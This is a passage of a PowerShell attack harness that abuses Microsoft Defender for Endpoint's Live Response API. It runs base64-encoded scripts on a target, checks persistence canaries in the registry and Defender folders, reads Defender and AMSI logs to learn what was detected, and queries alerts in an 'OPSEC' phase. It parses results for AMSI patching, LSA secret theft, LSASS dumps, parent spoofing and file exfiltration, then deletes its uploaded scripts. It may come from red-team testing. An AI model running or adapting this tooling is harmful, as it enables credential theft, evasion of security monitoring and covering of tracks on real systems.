    $si = New-Object System.Diagnostics.ProcessStartInfo
    $si.FileName = "C:\Windows\System32\notepad.exe"
    $si.UseShellExecute = $false
    $si.CreateNoWindow = $true
    $si.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
    $proc = [System.Diagnostics.Process]::Start($si)
    Write-Output "  Suspended notepad PID: $($proc.Id)"
    $proc.Kill()
    Write-Output "  Killed. CREATE_PROCESS=OK"
} catch { Write-Output "  ERROR: $_" }

Write-Output "`n=== DONE ==="
'@
$injectB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($injectCode))
$t7 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $injectB64 }
    )
}
$allResults["T7_INJECTION"] = $t7
Write-Host "  T7 Status: $($t7.Status)" -ForegroundColor $(if ($t7.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T7 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t7.Output.Substring(0, [Math]::Min(500, $t7.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# --- T8: TRANSCRIPT + PERSISTENCE VERIFICATION ---
Write-Host "`n[T8_PERSISTENCE] Cross-session persistence + transcript..." -ForegroundColor Yellow
$persistCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== PERSISTENCE + TRANSCRIPT VERIFICATION ==="

# 1. Check if previous canaries survived from iter1/iter2
Write-Output "[CANARY_CHECK]"
$dirs = @(
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads",
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs",
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp"
)
foreach ($d in $dirs) {
    if (Test-Path $d) {
        $canaries = Get-ChildItem $d -Filter "canary*" -ErrorAction SilentlyContinue
        if ($canaries) {
            Write-Output "  [$d]"
            foreach ($c in $canaries) {
                $content = Get-Content $c.FullName -First 1 -ErrorAction SilentlyContinue
                Write-Output "    $($c.Name) ($($c.Length)b) $($c.LastWriteTime) = $content"
            }
        }
    }
}

# 2. Check registry persistence from iter2
Write-Output "`n[REGISTRY_PERSIST]"
$regPaths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Diagnostics",
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Reliability",
    "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags"
)
foreach ($rp in $regPaths) {
    if (Test-Path $rp) {
        $val = Get-ItemProperty $rp -Name "iter2_canary" -ErrorAction SilentlyContinue
        if ($val) {
            Write-Output "  [$rp] iter2_canary = $($val.iter2_canary)"
        } else {
            Write-Output "  [$rp] iter2_canary = NOT_FOUND"
        }
    }
}

# 3. Env var persistence
Write-Output "`n[ENV_PERSIST]"
$machEnv = [Environment]::GetEnvironmentVariable("ITER2_CANARY", "Machine")
$userEnv = [Environment]::GetEnvironmentVariable("ITER2_CANARY", "User")
Write-Output "  Machine ITER2_CANARY: $machEnv"
Write-Output "  User ITER2_CANARY: $userEnv"

# 4. Transcript files from ALL sessions
Write-Output "`n[TRANSCRIPTS]"
$txDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
if (Test-Path $txDir) {
    $txFiles = Get-ChildItem $txDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "  Total transcript files: $($txFiles.Count)"
    foreach ($tf in ($txFiles | Select-Object -First 10)) {
        Write-Output "  $($tf.Name) | $($tf.Length)b | $($tf.LastWriteTime)"
    }
    # Read most recent transcript content (first 30 lines)
    if ($txFiles) {
        $newest = $txFiles[0]
        Write-Output "  --- NEWEST: $($newest.Name) ---"
        try {
            $lines = Get-Content $newest.FullName -First 30 -ErrorAction Stop
            foreach ($l in $lines) { Write-Output "    $l" }
        } catch { Write-Output "    LOCKED: $_" }
    }
}

# 5. Write new canary for iter3
Write-Output "`n[ITER3_CANARY]"
$canaryVal = "ITER3_$(Get-Random)_$(Get-Date -Format 'yyyyMMddHHmmss')"
foreach ($d in $dirs) {
    try {
        $canaryVal | Set-Content "$d\canary_iter3.txt" -Force
        Write-Output "  Written to $d"
    } catch { Write-Output "  WRITE_FAIL $d : $_" }
}

# 6. All files on disk from previous iterations
Write-Output "`n[DISK_STATE]"
$dlDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
if (Test-Path $dlDir) {
    $allFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "  Downloads: $($allFiles.Count) files"
    foreach ($f in $allFiles) {
        Write-Output "    $($f.Name) ($($f.Length)b) $($f.LastWriteTime)"
    }
}

Write-Output "`n=== DONE ==="
'@
$persistB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($persistCode))
$t8 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $persistB64 }
    )
}
$allResults["T8_PERSISTENCE"] = $t8
Write-Host "  T8 Status: $($t8.Status)" -ForegroundColor $(if ($t8.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T8 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t8.Output.Substring(0, [Math]::Min(500, $t8.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# --- T9: DEFENDER LOG DEEP READ ---
Write-Host "`n[T9_DEFENDER_LOGS] Internal Defender log analysis..." -ForegroundColor Yellow
$logCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== DEFENDER INTERNAL LOG ANALYSIS ==="

# 1. Defender Operational - what did it detect from our tests?
Write-Output "[DEFENDER_OPERATIONAL]"
try {
    $events = Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" -MaxEvents 30 -ErrorAction Stop |
        Select-Object TimeCreated, Id, LevelDisplayName, Message
    foreach ($e in $events) {
        $msg = "$($e.Message)".Replace("`r`n", " ").Replace("`n", " ")
        if ($msg.Length -gt 200) { $msg = $msg.Substring(0, 200) + "..." }
        Write-Output "  [$($e.TimeCreated)] ID=$($e.Id) $($e.LevelDisplayName): $msg"
    }
} catch { Write-Output "  ERROR: $_" }

# 2. AMSI logs - what did AMSI flag?
Write-Output "`n[AMSI_LOG]"
try {
    $amsi = Get-WinEvent -LogName "Microsoft-Windows-AMSI/Operational" -MaxEvents 20 -ErrorAction Stop
    Write-Output "  AMSI events: $($amsi.Count)"
    foreach ($a in ($amsi | Select-Object -First 10)) {
        $msg = "$($a.Message)".Replace("`r`n", " ")
        if ($msg.Length -gt 150) { $msg = $msg.Substring(0,150) + "..." }
        Write-Output "  [$($a.TimeCreated)] ID=$($a.Id): $msg"
    }
} catch { Write-Output "  AMSI log: $_" }

# 3. SENSE logs
Write-Output "`n[SENSE_LOG]"
try {
    $sense = Get-WinEvent -LogName "Microsoft-Windows-SENSE/Operational" -MaxEvents 10 -ErrorAction Stop
    foreach ($s in $sense) {
        $msg = "$($s.Message)".Replace("`r`n", " ")
        if ($msg.Length -gt 200) { $msg = $msg.Substring(0,200) + "..." }
        Write-Output "  [$($s.TimeCreated)] ID=$($s.Id): $msg"
    }
} catch { Write-Output "  SENSE log: $_" }

# 4. PowerShell script block logging
Write-Output "`n[PS_SCRIPTBLOCK]"
try {
    $psLogs = Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents 20 -ErrorAction Stop |
        Where-Object { $_.Id -eq 4104 }
    Write-Output "  ScriptBlock log events: $($psLogs.Count)"
    foreach ($pl in ($psLogs | Select-Object -First 5)) {
        $msg = "$($pl.Message)"
        if ($msg.Length -gt 200) { $msg = $msg.Substring(0,200) + "..." }
        Write-Output "  [$($pl.TimeCreated)] $msg"
    }
} catch { Write-Output "  PS log: $_" }

# 5. Security log - auditing our actions?
Write-Output "`n[SECURITY_AUDIT]"
try {
    $secEvents = Get-WinEvent -LogName "Security" -MaxEvents 50 -ErrorAction Stop |
        Where-Object { $_.Id -in @(4688,4689,4624,4672,4673,4674,4697,4698,4699,4700,4701,4702) } |
        Select-Object -First 15
    foreach ($se in $secEvents) {
        $msg = "$($se.Message)".Replace("`r`n", " ")
        if ($msg.Length -gt 150) { $msg = $msg.Substring(0,150) + "..." }
        Write-Output "  [$($se.TimeCreated)] ID=$($se.Id): $msg"
    }
} catch { Write-Output "  Security log: $_" }

# 6. SenseIR-specific logs
Write-Output "`n[SENSEIR_LOG]"
try {
    $sirLog = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\SenseIR*.log"
    $logFiles = Get-ChildItem $sirLog -ErrorAction SilentlyContinue
    Write-Output "  SenseIR log files: $($logFiles.Count)"
    foreach ($lf in ($logFiles | Select-Object -First 3)) {
        Write-Output "  --- $($lf.Name) ($($lf.Length)b) ---"
        try {
            $tail = Get-Content $lf.FullName -Tail 10 -ErrorAction Stop
            foreach ($line in $tail) { Write-Output "    $line" }
        } catch { Write-Output "    LOCKED: $_" }
    }
} catch { Write-Output "  ERROR: $_" }

Write-Output "`n=== DONE ==="
'@
$logB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($logCode))
$t9 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $logB64 }
    )
}
$allResults["T9_DEFENDER_LOGS"] = $t9
Write-Host "  T9 Status: $($t9.Status)" -ForegroundColor $(if ($t9.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T9 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t9.Output.Substring(0, [Math]::Min(500, $t9.Output.Length)))" -ForegroundColor Gray

# ========================================================================
#  PHASE 3: POST-TEST ADVANCED HUNTING OPSEC
# ========================================================================
Write-Host "`n========== PHASE 3: POST-TEST OPSEC ==========" -ForegroundColor Magenta

Start-Sleep -Seconds 15  # Let telemetry propagate

$postAlerts = Run-AdvancedQuery -Label "POST_ALERTS" -Query "DeviceAlertEvents | where DeviceName has '$deviceName' | where Timestamp > ago(2h) | summarize count() by Title | order by count_ desc"
$postTelemetry = Run-AdvancedQuery -Label "POST_TELEMETRY" -Query "DeviceEvents | where DeviceName has '$deviceName' | where Timestamp > ago(1h) | summarize count() by ActionType | order by count_ desc | take 25"
$postAV = Run-AdvancedQuery -Label "POST_AV" -Query "DeviceEvents | where DeviceName has '$deviceName' | where ActionType == 'AntivirusDetection' | where Timestamp > ago(1h) | project Timestamp, FileName, AdditionalFields | take 10"
$postCreds = Run-AdvancedQuery -Label "POST_CREDS" -Query "DeviceEvents | where DeviceName has '$deviceName' | where ActionType in ('DpapiAccessed','CredentialsBackup','SensitiveFileRead') | where Timestamp > ago(1h) | project Timestamp, ActionType, FileName, AdditionalFields | take 10"

# Show delta
if ($postAlerts -and $postAlerts.Results) {
    Write-Host "`n  POST-TEST ALERTS:" -ForegroundColor Red
    foreach ($r in $postAlerts.Results) {
        Write-Host "    $($r.Title) (x$($r.count_))" -ForegroundColor Red
    }
}

# ========================================================================
#  PHASE 4: DEEP RESULTS ANALYSIS
# ========================================================================
Write-Host "`n========== PHASE 4: DEEP ANALYSIS ==========" -ForegroundColor Magenta

$summaryTable = @()
foreach ($key in ($allResults.Keys | Sort-Object)) {
    $r = $allResults[$key]
    $status = $r.Status
    $outLen = 0
    if ($r.Output) { $outLen = $r.Output.Length }

    # Extract key findings
    $findings = @()
    if ($r.Output) {
        $out = $r.Output
        # AMSI patch
        if ($out -match "PATCHED orig=(.+?) now=(.+)") { $findings += "AMSI: orig=$($Matches[1]) now=$($Matches[2])" }
        if ($out -match "Post-test1: (.+)") { $findings += "PostAMSI: $($Matches[1])" }
        if ($out -match "MOD_NOT_FOUND|FUNC_NOT_FOUND|VP_FAIL") { $findings += "AMSI_FAIL: $($Matches[0])" }

        # LSA Secrets
        if ($out -match "Secret count: (\d+)") { $findings += "LSA_SECRETS: $($Matches[1])" }
        if ($out -match "NL.KM.*\[(\d+)b\]") { $findings += "NLKM: $($Matches[1])b" }
        if ($out -match "Cached.*NL\$(\d+)") { $findings += "CACHED_LOGONS" }

        # SenseIR
        if ($out -match "DUP_HANDLE[=_](\w+)") { $findings += "SIR_DUP: $($Matches[1])" }
        if ($out -match "PIPE\[.+?\]: (.+)") { $findings += "PIPE: $($Matches[1])" }
        if ($out -match "CREATE_PROCESS_ACCESS_OK") { $findings += "PARENT_SPOOF_OK!" }
        if ($out -match "CREATE_PROCESS_FAIL") { $findings += "PARENT_SPOOF_FAIL" }

        # Credential dump
        if ($out -match "DUMP_SUCCESS: (\d+) bytes") { $findings += "LSASS_DUMP: $($Matches[1])b" }
        if ($out -match "DUMP_FAIL|OPEN_FAIL") { $findings += "DUMP: $($Matches[0])" }

        # GetFile
        if ($out -match "SAVED (\d+) bytes.*at (.+)") { $findings += "SAVED: $($Matches[1])b" }
        if ($out -match "GETFILE: (.+)") { $findings += "EXFIL_PATH: $($Matches[1])" }

        # Scriptless
        if ($out -match "SUBMITTED|REJECTED") { $findings += $out.Substring(0, [Math]::Min(80, $out.Length)) }

        # Injection
        if ($out -match "ALL_ACCESS_SUCCESS|VM_READ_SUCCESS|QUERY_LIMITED") { $findings += $Matches[0] }
    }

    $findStr = if ($findings.Count -gt 0) { ($findings | Select-Object -First 3) -join " | " } else { "(check full output)" }

    $summaryTable += [PSCustomObject]@{
        Test = $key
        Status = $status
        OutLen = $outLen
        KeyFindings = $findStr
    }
}

Write-Host "`n  ====== ITERATION 3 RESULTS SUMMARY ======" -ForegroundColor White
Write-Host "  $('-' * 100)" -ForegroundColor Gray
foreach ($row in $summaryTable) {
    $color = switch ($row.Status) {
        "SUCCESS" { "Green" }
        "SUCCESS_NO_DL" { "Yellow" }
        "SUBMITTED" { "Red" }
        "REJECTED" { "Green" }
        default { "Red" }
    }
    Write-Host "  $($row.Test.PadRight(25)) $($row.Status.PadRight(15)) $("$($row.OutLen)b".PadRight(10)) $($row.KeyFindings)" -ForegroundColor $color
}

# ========================================================================
#  PHASE 5: FULL OUTPUT DUMP
# ========================================================================
Write-Host "`n========== PHASE 5: FULL OUTPUT DUMP ==========" -ForegroundColor Magenta

foreach ($key in ($allResults.Keys | Sort-Object)) {
    Write-Host "`n=== $key ===" -ForegroundColor Cyan
    $r = $allResults[$key]
    Write-Host "Status: $($r.Status)" -ForegroundColor Gray
    if ($r.Output) {
        # Print full output for important tests, truncated for scriptless probing
        if ($key -match "T6[a-f]") {
            Write-Host $r.Output.Substring(0, [Math]::Min(300, $r.Output.Length)) -ForegroundColor Gray
        } else {
            Write-Host $r.Output -ForegroundColor Gray
        }
    }
    if ($r.CommandInfo) {
        Write-Host "CommandInfo: $($r.CommandInfo)" -ForegroundColor DarkGray
    }
}

# ========================================================================
#  PHASE 6: CLEANUP
# ========================================================================
Write-Host "`n========== PHASE 6: CLEANUP ==========" -ForegroundColor Magenta

$scriptsToDelete = @("iter3_amsi_b64.ps1", "iter3_lsa_secrets.ps1", "iter3_senseir_deep.ps1", "iter3_comsvcs_dump.ps1", "iter3_getfile_exfil.ps1")
foreach ($sd in $scriptsToDelete) {
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$sd" -Headers $authH -Method DELETE -ErrorAction Stop
        Write-Host "  Deleted: $sd" -ForegroundColor Green
    } catch {
        Write-Host "  Delete failed: $sd ($_)" -ForegroundColor Yellow
    }
    Start-Sleep -Seconds 2
}

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$duration = (New-TimeSpan -Start ([DateTime]$startTs) -End ([DateTime]$endTs)).TotalMinutes
Write-Host "`n================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 3 COMPLETE" -ForegroundColor Cyan
Write-Host "  Duration: $([math]::Round($duration,1)) minutes" -ForegroundColor Cyan
Write-Host "  Tests: $($allResults.Count)" -ForegroundColor Cyan
Write-Host "  Success: $(($allResults.Values | Where-Object { $_.Status -match 'SUCCESS' }).Count)" -ForegroundColor Green
Write-Host "  Failed: $(($allResults.Values | Where-Object { $_.Status -match 'FAIL' }).Count)" -ForegroundColor Red
Write-Host "================================================================" -ForegroundColor Cyan
